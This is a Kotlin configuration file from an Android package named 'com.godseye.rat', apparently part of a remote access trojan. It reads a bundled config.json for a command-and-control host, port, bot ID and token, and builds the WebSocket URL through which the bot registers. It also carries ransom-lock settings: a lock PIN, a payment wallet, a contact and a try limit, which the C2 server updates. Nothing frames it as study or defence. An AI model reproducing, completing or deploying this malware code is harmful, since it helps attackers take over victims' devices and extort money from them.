package com.godseye.rat

import android.content.Context
import org.json.JSONObject

object Config {
    var host: String      = ""
    var port: Int         = 25947
    var botId: String     = ""
    var genId: String     = ""
    var tokenHash: String = ""
    var scheme: String    = "ws"
    var wsPath: String    = "/ws"

    // ransom lock — set by generator at build time, updated by C2
    var lockPin: String   = ""
    var wallet: String    = ""
    var contact: String   = ""
    var maxTries: Int     = 5

    fun load(ctx: Context) {
        try {
            val txt = ctx.assets.open("config.json").bufferedReader().use { it.readText() }
            val j   = JSONObject(txt)
            host      = j.optString("c2_host",     "")
            port      = j.optInt  ("c2_port",      25947)
            botId     = j.optString("bot_id",      "")
            genId     = j.optString("gen_id",      "")
            tokenHash = j.optString("token_hash",  "")
            scheme    = j.optString("scheme",      "ws")
            wsPath    = j.optString("path",        "/ws")
            lockPin   = j.optString("lock_pin",    "")
            wallet    = j.optString("wallet",      "")
            contact   = j.optString("contact",     "")
            maxTries  = j.optInt  ("max_tries",    5)
        } catch (_: Throwable) { }
    }

    fun wsUrl(): String =
        "$scheme://$host:$port$wsPath?bot=$botId&gen=$genId&tok=$tokenHash"

    fun httpBase(): String = "http://$host:$port"

    fun ready(): Boolean = host.isNotBlank() && port > 0
}